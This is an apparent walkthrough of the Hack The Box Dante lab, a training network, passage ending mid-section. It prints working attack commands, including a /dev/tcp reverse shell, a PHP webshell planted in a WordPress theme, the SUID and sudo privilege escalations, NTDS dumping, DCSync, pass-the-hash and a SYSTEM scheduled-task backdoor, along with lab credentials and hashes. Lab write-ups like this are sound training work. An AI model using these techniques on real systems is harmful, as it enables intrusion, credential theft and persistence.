# Hack The Box Dante Pro Lab — Complete Penetration-Testing Walkthrough

**Assessment:** Hack The Box Dante Pro Lab (authorized lab environment)  
**Investigation period:** October 2026  
**Final user-reported result:** **27/27 flags collected**  
**Starting point:** Kali Linux → HTB VPN → `10.10.110.100`  
**Last completed machine:** `DANTE-NIX07`, `172.16.1.19`  
**Note:** flag values are redacted in this public copy.  

> **Evidence conventions.** **Confirmed** means the particular login, shell, privilege or flag was captured in our lab session or preserved checkpoint. **Reconstructed** means a procedure reflects a demonstrated technique but the original command-by-command transcript is missing; treat snippets as explanatory templates, not verbatim history. **Unresolved** means no adequate contemporaneous evidence survives. This matters because some earlier sessions were reset and because public writeups sometimes gave hints before we independently verified them. The user's final 27/27 result is accepted as the overall outcome; the surviving notes explicitly identify 26 complete flag strings, plus a 27th flag-shaped `robots.txt` entry whose individual scoreboard submission wasn't preserved.

---

## Contents

1. [Scope, infrastructure and route topology](#1-scope-infrastructure-and-route-topology)
2. [First foothold: DANTE-WEB-NIX01](#2-first-foothold-dante-web-nix01)
3. [Internal reconnaissance and Ligolo pivot](#3-internal-reconnaissance-and-ligolo-pivot)
4. [DANTE-NIX02: LFI, restricted shell and OverlayFS](#4-dante-nix02-lfi-restricted-shell-and-overlayfs)
5. [DANTE-NIX03: SMB PCAP to Webmin root](#5-dante-nix03-smb-pcap-to-webmin-root)
6. [DANTE-NIX04: blog SQL injection and sudo bypass](#6-dante-nix04-blog-sql-injection-and-sudo-bypass)
7. [DANTE-WS01: forum upload and Druva inSync](#7-dante-ws01-forum-upload-and-druva-insync)
8. [DANTE-WS03: unrestricted upload and GodPotato](#8-dante-ws03-unrestricted-upload-and-godpotato)
9. [DANTE-DC01: MS17-010, domain discovery and backups](#9-dante-dc01-ms17-010-domain-discovery-and-backups)
10. [DANTE-WS02: Windows service misconfiguration](#10-dante-ws02-windows-service-misconfiguration)
11. [Second subnet: DANTE-DC02 and separate AD domain](#11-second-subnet-dante-dc02-and-separate-ad-domain)
12. [DANTE-ADMIN-NIX05: SSH and PwnKit](#12-dante-admin-nix05-ssh-and-pwnkit)
13. [DANTE-ADMIN-NIX06: hashed SSH clue and sudo group](#13-dante-admin-nix06-hashed-ssh-clue-and-sudo-group)
14. [DANTE-SQL01: leaked SQL password to SYSTEM](#14-dante-sql01-leaked-sql-password-to-system)
15. [Last box: DANTE-NIX07 / Jenkins](#15-last-box-dante-nix07--jenkins)
16. [Full recovered flag inventory](#16-full-recovered-flag-inventory)
17. [Credentials and attack dependencies](#17-credentials-and-attack-dependencies)
18. [Dead ends, diagnostics and lessons](#18-dead-ends-diagnostics-and-lessons)
19. [Cleanup and remediation](#19-cleanup-and-remediation)

---

## 1. Scope, infrastructure and route topology

The engagement began with the HTB VPN and the external Dante host. The firewall endpoint `10.10.110.2` was specifically **out of scope**; we did not treat it as an attack target. The internal networks were investigated through validated, in-lab pivots.

### 1.1 Address book

| Host | IP / interface | OS / role | Notable entry point |
|---|---|---|---|
| DANTE-WEB-NIX01 | `10.10.110.100`, `172.16.1.100` | Ubuntu, web/FTP | WordPress 5.4.1 on TCP65000, anonymous FTP |
| DANTE-NIX02 | `172.16.1.10` | Linux | HTTP LFI, SSH, restricted `lshell` |
| DANTE-NIX03 | `172.16.1.17` | Linux | Anonymous SMB, Webmin 1.900/TCP10000 |
| DANTE-NIX04 | `172.16.1.12` | Linux | AppGini blog, SSH, MySQL |
| DANTE-WS01 | `172.16.1.13` | Windows | XAMPP forum `/discuss` |
| DANTE-WS02 | `172.16.1.101` | Windows | FileZilla FTP, SMB, WinRM |
| DANTE-WS03 | `172.16.1.102` | Windows | Marriage registration site / PHP upload |
| DANTE-DC01 | `172.16.1.20` | Windows, `DANTE.local` DC | SMBv1/MS17-010, later AD access |
| DANTE-SQL01 | `172.16.1.5` | Windows Server 2016 | FTP, SMB, MS SQL SQLEXPRESS/1433 |
| DANTE-NIX07 | `172.16.1.19` | Ubuntu, Jenkins | Jenkins 2.240 on TCP8080 |
| DANTE-FW01 | `172.16.1.1` | pfSense gateway | Route only; not exploited |
| DANTE-DC02 | `172.16.2.5` | Windows Server 2019, `DANTE.ADMIN` DC | Kerberos, LDAP, SMB, WinRM |
| DANTE-ADMIN-NIX05 | `172.16.2.101` | Ubuntu 20.04 | SSH, vulnerable polkit |
| DANTE-ADMIN-NIX06 | `172.16.2.6` | Ubuntu 18.04 | SSH, vulnerable polkit / sudo group |

**Important:** `DANTE.local` and `DANTE.ADMIN` were **different Active Directory domains**, with no trust established by our DC01 domain enumeration. A domain credential or local Administrator hash is not automatically portable across hosts.

### 1.2 Conceptual network graph

```text
Kali Linux -- HTB VPN (tun0)
   |
   |  10.10.110.100:21,22,65000
   v
DANTE-WEB-NIX01 (www-data -> james -> euid 0)
   |  ens160/ethX: 172.16.1.100
   |  Ligolo 'dante' tunnel
   v
172.16.1.0/24 (NIX02/03/04, WS01/02/03, SQL01, NIX07, DC01)
   |
   +-- DANTE-DC01 (SYSTEM), secondary Ligolo 'dante2'
   |      |
   |      v
   |   172.16.2.5 DANTE-DC02 (jbercov -> domain Administrator)
   |      |
   |      +-- Agent launched on DC02, Ligolo 'dante3'
   |              |
   |              v
   |           172.16.2.101 NIX05 (julian -> root)
   |              |
   |              v
   |           172.16.2.6 NIX06 (julian -> plongbottom -> root)
   |              |
   |              +--> /home/julian/Desktop/SQL -> SQL01 credential
   |              +--> DC02 Jenkins.bat -> Jenkins admin credential
   |
   +-- SQL01 (sophie -> MSSQL service -> SYSTEM)
   +-- NIX07 Jenkins (admin console -> jenkins -> ian/disk -> root flag)
```

The boxes were not necessarily finished in the order of this graph: the investigation revisited earlier hosts to retrieve credentials needed later. The chapters follow first foothold → network pivot → earlier internal machines → administrative subnet → final unresolved targets.

### 1.3 Initial VPN verification

The first checkpoint showed Kali on `tun0` with `10.10.15.82/23`, reaching `10.10.110.0/24` through `10.10.14.1`. On the later October 24 session Kali used `10.10.16.53`. Always replace callback IPs when a VPN session changes.

```bash
ip -br addr show tun0
ip route get 10.10.110.100
sudo nmap -sn -n -e tun0 -PE -PS22,80,443,445,3389 \
  -PA80,443 --reason -oA host-discovery 10.10.110.0/24
sudo nmap -sS -p- -Pn -n -T4 --reason --open \
  -oA web-full 10.10.110.100
sudo nmap -sV -sC -Pn -n -p 21,22,80,445,65000 \
  -oA web-services 10.10.110.100
```

Initial externally exposed services: vsftpd 3.0.3 (`21`), OpenSSH (`22`), Apache 2.4.41 (`65000`). Ports 80/445 were filtered at the early scan.

---

## 2. First foothold: DANTE-WEB-NIX01

### 2.1 Anonymous FTP and the critical to-do list

FTP anonymous login worked, but passive-mode directory listings stalled: the server advertised an internal passive data address. **Active FTP** resolved it.

```bash
# Historical Kali VPN IP shown; use your live tun0 IP in another session.
curl -v --ftp-port 10.10.15.82 -u 'anonymous:anonymous@' \
  'ftp://10.10.110.100/'
curl -fsS --ftp-port 10.10.15.82 -u 'anonymous:anonymous@' \
  -o todo.txt 'ftp://10.10.110.100/Transfer/Incoming/todo.txt'
cat todo.txt
```

Evidence from `/Transfer/Incoming/todo.txt`:

```text
- Finalize Wordpress permission changes - PENDING
- Update links to to utilize DNS Name prior to changing to port 80 - PENDING
- Remove LFI vuln from the other site - PENDING
- Reset James' password to something more secure - PENDING
- Harden the system prior to the Junior Pen Tester assessment - IN PROGRESS
```

That immediately suggested WordPress, misconfigured site links, an LFI on another internal site, and a likely weak James password.

### 2.2 Enumerating WordPress behind a broken Host header

The base Apache page appeared at `/`, while WordPress was installed at `/wordpress/`. The application redirected to an unreachable internal address or to the wrong TCP port. Sending the correct `Host` header fixed access **without connecting to the internal IP directly**:

```bash
curl -i -H 'Host: 172.16.1.11:65000' \
  'http://10.10.110.100:65000/wordpress/'

wpscan --url 'http://10.10.110.100:65000/wordpress/' \
  --headers 'Host: 172.16.1.11:65000' \
  --ignore-main-redirect --force \
  --enumerate p,t,u --plugins-detection passive
```

WordPress version **5.4.1** and theme **Twenty Twenty 1.2** were observed. `james` was confirmed as a real login name by the difference between “unknown user” and “incorrect password” responses.

A historical WPScan run reported `james / Toyota`, but an earlier single-candidate run had been a **false positive**. We only treated this credential as real after later interactive browser authentication succeeded. Case mattered: `Toyota` is not `toyota`.

A historical command for the wordlist scan was:

```bash
wpscan --url 'http://10.10.110.100:65000/wordpress/' \
  --headers 'Host: 172.16.1.11:65000' \
  --ignore-main-redirect --force \
  -U james -P rockyou-resume2.txt \
  --password-attack wp-login --max-threads 5 --max-retries 1
```

### 2.3 Authenticated theme editor to `www-data` command execution

With James' WordPress administrative session, the built-in theme editor could modify the active theme's `404.php`. A guarded PHP handler was placed in that file and tested through a deliberately nonexistent WordPress page. **A 404 HTTP status was expected:** the relevant proof was a marker and the output of `id` in the response body.

Illustrative *equivalent* PHP probe (the original editor payload is not preserved byte-for-byte):

```php
<?php
if (isset($_GET['dante_shell']) && $_GET['dante_shell'] === 'dante-shell-2026') {
    echo "DANTE_PHP_TEST\n";
    passthru('id');
}
?>
```

Test:

```bash
curl -sS -H 'Host: 172.16.1.11:65000' \
  'http://10.10.110.100:65000/wordpress/?p=99999999&dante_shell=dante-shell-2026'
```

**Confirmed:** PHP executed under `www-data`.

### 2.4 Reverse shell, James account and SUID root

A Kali listener was started:

```bash
nc -lvnp 4444
```

The PHP handler was changed to launch a reverse Bash connection. The earlier successful run used callback `10.10.16.58:4444` (the VPN address of that session):

```bash
bash -c 'bash -i >& /dev/tcp/10.10.16.58/4444 0>&1'
```

After triggering the WordPress URL, Kali received an interactive callback as `www-data`. The recovered James password also worked against the Linux account:

```bash
su - james
# Password: Toyota
id
cat /home/james/flag.txt
```

**James flag:** `DANTE{REDACTED}`

SUID enumeration revealed a root-owned SUID `find` executable:

```bash
find / -xdev -type f -perm -4000 2>/dev/null
ls -l /usr/bin/find
/usr/bin/find /dev/null -exec /bin/bash -p \; -quit
id
cat /root/flag.txt
```

`id` showed `uid=1001(james)` with **`euid=0(root)`**. This is **effective root**, not a changed real UID.

**Root flag:** `DANTE{REDACTED}`

### 2.5 Additional early flag-shaped text

The Apache `robots.txt` had a disallow entry containing `DANTE{REDACTED}`. It was **observed**, but the surviving checkpoint did not establish whether that particular string was submitted and accepted as one of the 27. It is separately tagged in the final inventory; don't quietly represent it as verified submission evidence.

---

## 3. Internal reconnaissance and Ligolo pivot

### 3.1 Network discovery from the first compromised host

`DANTE-WEB-NIX01` also had `172.16.1.100/24` and access to the lab internal subnet. Since `nmap` was absent locally, lightweight ICMP and Python TCP connect tests were used before setting up a proper pivot.

```bash
ip -br -4 addr
ip -4 route
for last in 1 5 10 12 13 17 19 20 101 102; do
  echo "===== 172.16.1.$last ====="
  ping -c 1 -W 1 "172.16.1.$last" | grep -E 'bytes from|100% packet loss'
done
```

The confirmed open-port sample from the first internal sweep:

| Internal host | Observed open TCP ports (selected scan) |
|---|---|
| `.1` | 80, 443 |
| `.5` | 21,111,135,139,445,1433,5985 |
| `.10` | 22,80,139,445 |
| `.12` | 21,22,80,443,3306 |
| `.13` | 80,443,445 |
| `.17` | 80,139,445; later Webmin 10000 |
| `.19` | 80,8080 |
| `.20` | 22,53,80,88,135,139,389,443,445,464,636,3268,3269,3389,5985,9389 |
| `.101` | 21,135,139,445,5985 |
| `.102` | 80,135,139,443,445,3306,3389,5985 |

Port absence in a bounded scan is **not** proof the service does not exist.

### 3.2 Stable SSH foothold and Ligolo-ng

After owning James' Linux account, SSH became a stable alternative to keeping a WordPress reverse shell alive:

```bash
ssh james@10.10.110.100
# Password: Toyota
# Later validated SSH key: ~/.ssh/dante_lab
```

Ligolo-ng established user-space TCP routing from Kali into the internal network. Historical interface labels:

- `dante`: first pivot through WEB-NIX01 into `172.16.1.0/24`.
- `dante2`: later through DC01 for the administrative network.
- `dante3`: later through DC02 for hosts reachable from that domain controller.

Representative Kali setup (match the installed Ligolo version's CLI, since command syntax changes by release):

```bash
sudo ip tuntap add user "$(whoami)" mode tun dante
sudo ip link set dante up
sudo ip route replace 172.16.1.0/24 dev dante
./proxy -selfcert -laddr 0.0.0.0:11601
```

A Ligolo agent on the compromised host connected back to the proxy. The shell or interactive proxy selected the agent and started the `dante` tunnel. Afterward Kali could scan only the scoped routed subnet:

```bash
ip route get 172.16.1.19
nmap -sT -sV -Pn -n -p 22,80,445,1433,5985,8080,10000 172.16.1.19
```

The actual October 24 agent certificate fingerprint was:

```text
7F3AF4444625BD189208A72428DF5EFB6EED788DA0AEF3B612EF5E3B10CCA6D6
```

This fingerprint is tied to that Kali proxy instance, not a universal certificate value.

---

## 4. DANTE-NIX02: LFI, restricted shell and OverlayFS

**Target:** `172.16.1.10`. **Previously completed:** user + root.

### 4.1 HTTP LFI disclosure

The earlier checkpoint explicitly records an LFI in `/nav.php?page=...` which revealed credentials associated with Margaret. The **exact successful traversal string and retrieved file name are not preserved**. A safe reconstruction for testing the file-read behavior would have begun with requests shaped like:

```bash
curl -i 'http://172.16.1.10/nav.php?page=../../../../etc/passwd'
```

Do not present that example as a captured successful payload. The subsequent **verified** credential was `margaret:Welcome1!2@3#`.

### 4.2 SSH to restricted `lshell`; escape through Vim

```bash
ssh margaret@172.16.1.10
# Password: Welcome1!2@3#
```

The server restricted commands through `lshell`, but Vim was available. Inside Vim:

```vim
:set shell=/bin/bash
:shell
```

This escaped the command whitelist and created a Bash shell. Verification showed `uid=1001(margaret)`.

**User flag:** `DANTE{REDACTED}`

### 4.3 Root through CVE-2023-0386

The October 15 checkpoint states that NIX02 had been elevated using **CVE-2023-0386**, the OverlayFS/FUSE copy-up privilege-escalation issue. It recorded root and the second flag but did **not** preserve the exact exploit repository, invocation, or output. Accordingly this is an explanation of the completed route rather than fabricated exact commands.

Practical checks before applying the chosen PoC were kernel version, OverlayFS and FUSE availability, and mount conditions:

```bash
uname -a
lsmod | grep -E 'overlay|fuse'
command -v fusermount
mount | grep overlay
id
```

**Root flag:** `DANTE{REDACTED}`

### 4.4 Post-exploitation artifacts and a separate possible hijack path

The later NIX02 reconnection found `/home/frank/apache_restart.py` importing `urllib`; `/home/frank/urllib/__init__.py` contained an attacker-authored reverse-shell callback. This is consistent with **Python import hijacking**, but the available log **does not show** that hijack actually produced the historical root shell. Therefore we don't substitute it for the checkpoint's CVE-2023-0386 completion method.

A Slack archive under Frank's Downloads also exposed old `margaret`/`frank` passwords; these were historical and did not establish current access to other boxes.

---

## 5. DANTE-NIX03: SMB PCAP to Webmin root

**Target:** `172.16.1.17`. **Observed flag count:** one.

An anonymous SMB share named `forensics` exposed a packet-capture artifact named `monitor`. The recorded investigative progression was share listing → capture retrieval → traffic analysis → identifying Webmin credentials → authenticating to Webmin as root.

```bash
smbclient -N -L //172.16.1.17
smbclient -N //172.16.1.17/forensics
# Inside smbclient: ls ; get monitor ; exit
file monitor
capinfos monitor
tshark -r monitor -q -z endpoints,ip
```

The captured authentication material ultimately led to **Webmin** `admin:Password6543`. The Webmin service responded on **HTTP**, not HTTPS, at:

```text
http://172.16.1.17:10000/
```

Headers included `Server: MiniServ/1.900`. After login, the authenticated administrative command console executed with root privileges; this was confirmed on the actual host.

```bash
curl -sSI 'http://172.16.1.17:10000/'
# Browser: log in as admin, check Webmin Command Shell, then `id`.
```

**Root flag:** `DANTE{REDACTED}`

**Caution:** The PCAP also contained older `172.16.88.x` addresses. Those were **historical packet endpoints**; they did not justify treating `172.16.88.0/24` as a live, newly authorized subnet.

---

## 6. DANTE-NIX04: blog SQL injection and sudo bypass

**Target:** `172.16.1.12`. **Flags:** SQLi + user + root.

### 6.1 AppGini blog and SQL injection

An AppGini-backed site offered a blog/forum application. A SQL injection was used to enumerate application data, including an MD5 password hash for **Ben**. The exact injectable parameter and full SQLMap invocation are absent from the saved transcript, so no invented vulnerable URL is supplied here.

The relevant investigative sequence was:

```bash
curl -i 'http://172.16.1.12/'
# Identify the AppGini login/blog endpoints and test the actual observed parameter.
# Export the MD5 hash from the demonstrated SQL injection.
```

Recovered MD5:

```text
442179ad1de9c25593cabf625c0badb7
```

The plaintext was **`Welcometomyblog`**, and it subsequently authenticated Linux SSH as `ben`. This makes the application-to-OS credential reuse independently meaningful.

**Application SQL injection flag:** `DANTE{REDACTED}`

### 6.2 Ben's SSH account

```bash
ssh ben@172.16.1.12
# Password: Welcometomyblog
id
```

**Ben flag:** `DANTE{REDACTED}`

### 6.3 sudo UID `-1` bypass (CVE-2019-14287)

The checkpoint records the successful sudo escalation using a negative user ID:

```bash
sudo -l
sudo -u#-1 /bin/bash
id
```

The vulnerability arises in older sudo configurations with a restrictive `Runas` list that unexpectedly accepts the numeric `-1` UID. The result was a root context despite an intended exclusion. **Do not assume the bypass works on patched sudo or without the prerequisite sudoers permission.**

**Root flag:** `DANTE{REDACTED}`

A root-password hash recovered from NIX04 later provided the **Julian** password (`manchesterunited`) used to access ADMIN-NIX05 and NIX06. That cross-host dependency was discovered later; it was not the NIX04 privilege-escalation mechanism.

---

## 7. DANTE-WS01: forum upload and Druva inSync

**Target:** `172.16.1.13`. **Flags:** Gerald + SYSTEM.

### 7.1 XAMPP forum foothold

Port 80 hosted an XAMPP application at `/discuss`. The application's `admin:admin` account was valid and enabled a PHP upload route. The resulting server-side PHP execution provided a Windows shell associated with user `gerald`.

```bash
curl -i 'http://172.16.1.13/discuss/'
# Authenticated forum upload step was completed through the web interface.
# After the PHP callback:
#   whoami
#   hostname
#   whoami /priv
```

**Gerald flag:** `DANTE{REDACTED}`

The checkpoint also records an autologon/LSA credential `gerald:SomeoneSaveMe98`, but this credential was **recovered**, not specifically proved by that alone to have been used for the web upload.

### 7.2 SYSTEM via vulnerable Druva inSync service

Local Windows service enumeration discovered a Druva inSync component affected by **CVE-2020-5752**, which exposed a route to run code as **NT AUTHORITY\SYSTEM**. The exact exploit script invocation isn't present in the saved session and should not be replaced with an untested payload.

Representative local checks:

```powershell
hostname
whoami /priv
Get-CimInstance Win32_Service | Where-Object { $_.Name -match 'Druva|inSync' -or $_.DisplayName -match 'Druva|inSync' } |
    Select-Object Name,DisplayName,StartName,PathName,State
```

**SYSTEM flag:** `DANTE{REDACTED}`

### 7.3 Post-exploitation SAM and pass-the-hash proof

WS01's local Administrator NTLM hash was recovered:

```text
d0629f5539666892bf9ba4b34daa434c
```

The recorded, successful external proof used:

```bash
impacket-smbclient -hashes :d0629f5539666892bf9ba4b34daa434c \
  Administrator@172.16.1.13

impacket-psexec -hashes :d0629f5539666892bf9ba4b34daa434c \
  Administrator@172.16.1.13
```

`psexec` established SYSTEM execution. `wmiexec` timed out over DCOM/RPC; that failure did not invalidate the working SMB credential. The recovered hash was later rejected on unrelated Windows hosts.

---

## 8. DANTE-WS03: unrestricted upload and GodPotato

**Target:** `172.16.1.102`. **Flags:** Blake + Administrator/SYSTEM.

The marriage registration website accepted a PHP file uploaded through its **groom image** feature. The uploaded file executed in the web context and returned a shell as local user `blake`.

**User flag:** `DANTE{REDACTED}`

Post-exploitation checks showed:

```powershell
whoami
whoami /priv
```

The account had `SeImpersonatePrivilege: Enabled`, allowing token impersonation through a suitable privileged-service interaction. The actual test used the **GodPotato-NET4** implementation copied to:

```text
C:\Users\Public\gp.exe
```

Historical transfer used a Python HTTP file server on Kali (or the WEB-NIX01 relay), then a PowerShell download. For any reproduction, **start the server before attempting the download**:

```bash
# Kali: directory containing the authorized-lab executable
python3 -m http.server 8002 --bind 0.0.0.0 --directory /tmp/tools
```

The copied file was 57,344 bytes. Executing the GodPotato PoC under the vulnerable service-user context yielded SYSTEM and the second flag. Exact command arguments were not preserved.

**SYSTEM flag:** `DANTE{REDACTED}`

This technique relies on the *actual* token privilege, not simply knowing that a Windows box is old.

---

## 9. DANTE-DC01: MS17-010, domain discovery and backups

**Target:** `172.16.1.20`; Windows Server 2012 R2, domain `DANTE.local`. **Flags:** Katwamba desktop and AD attribute.

### 9.1 SMBv1 exploit to SYSTEM

Services 53, 88, 389, 445, 464, 636, 3268, 3269, 5985 and 9389 identified a DC. The recorded successful access route was **MS17-010** using a modified Python 2 script based on the `worawit/MS17-010` project, saved as:

```text
~/htb-recon/MS17-010/zzz_dc01.py
```

The modified script's `smb_pwn()` post-exploitation component was configured to execute a PowerShell callback; the host-side reverse shell was routed through WEB-NIX01. The original edited script was about 43 KB and 1,079 lines. **The full verified payload bytes are not preserved in the checkpoint**, so a generic invocation alone is not a guaranteed working reproduction.

Useful preserved reconnaissance and verification:

```bash
cd ~/htb-recon/MS17-010
python2 -c 'import impacket; print("Impacket available")'
grep -nE 'def smb_pwn|def service_exec|def exploit' zzz_dc01.py
# Actual modified exploit had a target argument and a configured payload.
```

The resultant shell verified:

```powershell
hostname
whoami
# DANTE-DC01
# nt authority\system
```

### 9.2 Two domain flags

The user flag was on Katwamba's desktop:

```powershell
Get-Content 'C:\Users\katwamba\Desktop\flag.txt'
```

**Katwamba flag:** `DANTE{REDACTED}`

Directory enumeration revealed an additional flag in the **Info** property of AD account `mrb3n`:

```powershell
Import-Module ActiveDirectory
Get-ADUser mrb3n -Properties Info,Description | Select-Object SamAccountName,Info,Description
```

**AD account flag:** `DANTE{REDACTED}`

### 9.3 Export the domain database and crack a useful account

A SYSTEM shell created an NTDS Install From Media backup:

```powershell
ntdsutil.exe "activate instance ntds" "ifm" "create full C:\Windows\Temp\dante-ifm" quit quit
```

The recovered files included `ntds.dit`, `SYSTEM` and `SECURITY`. They were archived and transmitted using the WEB-NIX01 pivot as a file relay, then analyzed offline on Kali:

```bash
impacket-secretsdump \
  -ntds '/tmp/dante-ifm/Active Directory/ntds.dit' \
  -system '/tmp/dante-ifm/registry/SYSTEM' \
  -security '/tmp/dante-ifm/registry/SECURITY' LOCAL

john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt /tmp/dante-domain.hashes
john --show --format=NT /tmp/dante-domain.hashes
```

One independently cracked account was `mrb3n:Welcome1`. A separate `katwamba` domain password `DishonestSupermanDiablo5679` was recovered from an LSA DefaultPassword secret and checked against the NTLM hash.

**Important:** this DC's domain dump did not establish a trust with `DANTE.ADMIN`; we did not use its hashes as if they automatically authenticated to DC02.

### 9.4 Recover the employee backup workbook

Katwamba's desktop contained:

```text
C:\Users\katwamba\Desktop\employee_backup.xlsx
```

The workbook was transferred through the existing pivot to Kali (`/tmp/employee_backup.xlsx`) and parsed as a spreadsheet. One historically important row was:

```text
jbercov | 4567Holiday1
```

The password in this row was outdated, but the **username** was later used to obtain an AS-REP from `DANTE.ADMIN`.

Other significant historical rows included `plongbottom:PowerfixSaturdayClub777`, ultimately proven valid on NIX06. Merely appearing in an old workbook did not imply validity everywhere.

### 9.5 Browser history reveals the administrative subnet

The Firefox history database in the Katwamba profile was:

```text
C:\Users\katwamba\AppData\Roaming\Mozilla\Firefox\Profiles\6o1ryota.default-release\places.sqlite
```

After copying it to Kali:

```bash
sqlite3 places.sqlite \
  'SELECT url,title FROM moz_places WHERE url LIKE "%172.16.2.%";'
```

It contained:

```text
2020-09-29 18:53:50 | http://172.16.2.101:8000/test.html | The Admin Subnet
```

This is the **in-lab provenance** of our administrative-network clue. Later, DC02 Administrator's desktop `Note.txt` confirmed that discovering the subnet from DC01 browser history was intended.

---

## 10. DANTE-WS02: Windows service misconfiguration

**Target:** `172.16.1.101`. **Flags:** user + privileged.

Initial scans showed FileZilla Server 0.9.60 beta (`21`), Windows RPC/SMB (`135,139,445`) and WinRM (`5985`). Null/anonymous RPC, anonymous FTP and reuse of WS01/WS03 Administrator hashes failed. WS02 was initially one of the difficult remaining targets.

The later October 23 session confirms that **both flags were recovered**, and that elevated command execution was achieved by reconfiguring the Windows service **`IObitUnSvr`**. The service start attempt returned Windows error **1053**, but the attacker-controlled command had already run and written a proof/flag file. The precise **initial Windows login source, username/password, service DACL evidence, and original `sc config` payload** were not preserved in the accessible transcript. Rather than invent them, the steps below show the verification points a reproducible report should contain.

```powershell
# Run from the actual authenticated WS02 command context:
hostname
whoami /all
sc.exe qc IObitUnSvr
sc.exe sdshow IObitUnSvr
Get-CimInstance Win32_Service -Filter "Name='IObitUnSvr'" |
  Select-Object Name,StartName,PathName,State
```

If the authenticated non-admin principal has `SERVICE_CHANGE_CONFIG`, the service executable path can be changed to a controlled command. Successful elevated execution can occur even if Windows later reports a service timeout / **1053** because the payload is not a conventional long-running Windows service. The actual successful run was confirmed by its output file; the return code alone was misleading.

**WS02 user flag:** `DANTE{REDACTED}`  
**WS02 privileged flag:** `DANTE{REDACTED}`

**Evidence limitation:** Exact flag paths and the initial credential recovery mechanism are not available. This is a documented successful technique, **not** a fabricated byte-for-byte replay.

---

## 11. Second subnet: DANTE-DC02 and separate AD domain

**Target:** `172.16.2.5`, Windows Server 2019, domain `DANTE.ADMIN`. **Flags:** user + Domain Administrator.

This chapter is based on the independent, longer `DANTE-DC02.md` session writeup.

### 11.1 Set up the second pivot

DC01 could reach DC02 even when Kali's first tunnel could not reach all administrative hosts. A second Ligolo agent on DC01 connected back to Kali; its tunnel interface was `dante2`:

```bash
sudo ip route replace 172.16.2.5/32 dev dante2
ip route get 172.16.2.5
nc -nvz -w 5 172.16.2.5 5985
nxc smb 172.16.2.5
ldapsearch -x -H ldap://172.16.2.5 -s base -b '' defaultNamingContext dnsHostName
```

`DANTE.ADMIN` was a distinct directory tree from `DANTE.local`. Anonymous RootDSE was readable, but ordinary anonymous share/RID enumeration did not yield access.

### 11.2 AS-REP roasting with a username from the backup

The DC01 workbook listed **`jbercov`** with an obsolete employee password. Testing the username for missing Kerberos preauthentication returned a roastable AS-REP:

```bash
impacket-GetNPUsers 'DANTE.ADMIN/' \
  -dc-ip 172.16.2.5 \
  -usersfile ~/dante-restart/admin-network/users.txt \
  -no-pass -format hashcat \
  -outputfile ~/dante-restart/admin-network/asrep.hashes

john --format=krb5asrep \
  --wordlist=/usr/share/wordlists/rockyou.txt \
  ~/dante-restart/admin-network/asrep.hashes
john --show --format=krb5asrep ~/dante-restart/admin-network/asrep.hashes
```

Observed crack:

```text
myspace7 ($krb5asrep$23$jbercov@DANTE.ADMIN)
1 password hash cracked, 0 left
```

### 11.3 WinRM user shell and AD ACL discovery

```bash
nxc winrm 172.16.2.5 -d DANTE.ADMIN -u jbercov -p 'myspace7'
evil-winrm -i 172.16.2.5 -u jbercov -p 'myspace7'
```

The session authenticated as `DANTE\jbercov`, a non-Domain-Admin account with Remote Management Users membership. The first flag was at:

```powershell
Get-Content C:\Users\jbercov\Desktop\flag.txt
```

**User flag:** `DANTE{REDACTED}`

ACL enumeration disclosed `jbercov` was granted directory replication extended rights on the domain root (including the `Replicating Directory Changes`, `All`, and `Filtered Set` rights):

```powershell
(Get-Acl 'AD:\DC=DANTE,DC=ADMIN').Access |
  Where-Object { $_.IdentityReference -match 'jbercov' } |
  Select-Object IdentityReference,ActiveDirectoryRights,ObjectType,AccessControlType
```

This is an unsafe **DCSync** delegation, despite the ordinary user's group membership.

### 11.4 DCSync and Administrator pass-the-hash

```bash
impacket-secretsdump -just-dc-user Administrator \
  -dc-ip 172.16.2.5 \
  'DANTE.ADMIN/jbercov:myspace7@172.16.2.5'
```

Recovered Administrator NTLM:

```text
4c827b7074e99eefd49d05872185f7f8
```

Use **only the NT component** with Evil-WinRM `-H`, not `LM:NT`:

```bash
evil-winrm -i 172.16.2.5 -u Administrator \
  -H '4c827b7074e99eefd49d05872185f7f8'
```

`whoami /groups` confirmed Domain Admin / Enterprise Admin membership. The second flag:

```powershell
Get-Content C:\Users\Administrator\Desktop\flag.txt
```

**Administrator flag:** `DANTE{REDACTED}`

### 11.5 Preserve a stable third Ligolo agent on DC02

One attempt to run the Ligolo agent inside a WinRM interactive session dropped unexpectedly. On DC02, the stable approach was a Windows Scheduled Task executing the agent as `SYSTEM`:

```powershell
$exe = 'C:\Users\Public\ligolo-agent.exe'
$fp  = '7F3AF4444625BD189208A72428DF5EFB6EED788DA0AEF3B612EF5E3B10CCA6D6'
$task = 'DanteLab-Ligolo-DC02'
$action = New-ScheduledTaskAction -Execute $exe -Argument "-connect 10.10.16.53:11601 -accept-fingerprint $fp"
$principal = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
Register-ScheduledTask -TaskName $task -Action $action -Principal $principal -Force | Out-Null
Start-ScheduledTask -TaskName $task
Get-ScheduledTask -TaskName $task | Select-Object TaskName,State
```

On Kali, the selected `dante3` tunnel and host-specific route provided reachability to NIX05:

```bash
sudo ip route replace 172.16.2.101/32 dev dante3
ip route get 172.16.2.101
nc -nvz -w 5 172.16.2.101 22
```

The proxy process sometimes complained it lacked permission to add routes; Kali's manually configured route succeeded once the TUN interface and agent were active. Only one tunnel process should own a given TUN device at a time.

---

## 12. DANTE-ADMIN-NIX05: SSH and PwnKit

**Target:** `172.16.2.101`, Ubuntu 20.04. **Recovered flag:** root.

### 12.1 Working Julian credential

The earlier NIX04 compromise had exposed a shadow password hash for `julian`, whose recovered plaintext was `manchesterunited`. We then validated the credential on NIX05:

```bash
ssh julian@172.16.2.101
# Password: manchesterunited
hostname
id
sudo -n -l
```

The account was `uid=1001(julian)` and did not have sudo access.

### 12.2 Privilege escalation choices

Enumeration found `/usr/sbin/readfile`, a custom setuid/setgid root binary with a stack overflow. Static analysis found `strcpy(argv[1])` into an 80-byte buffer, `setresuid(0,0,0)`, a saved return-address offset of **88 bytes**, and dangerous SUID behavior. However, **we did not complete this box by exploiting that buffer overflow**.

The independently verified successful technique was **PwnKit (CVE-2021-4034)**: installed `policykit-1` was `0.105-26ubuntu1`, predating the Focal patched release. We compiled and copied `berdav/CVE-2021-4034`:

```bash
# Kali: clone and package the tool
cd /tmp
git clone https://github.com/berdav/CVE-2021-4034.git dante-pwnkit
tar czf /tmp/dante-pwnkit.tar.gz -C /tmp dante-pwnkit
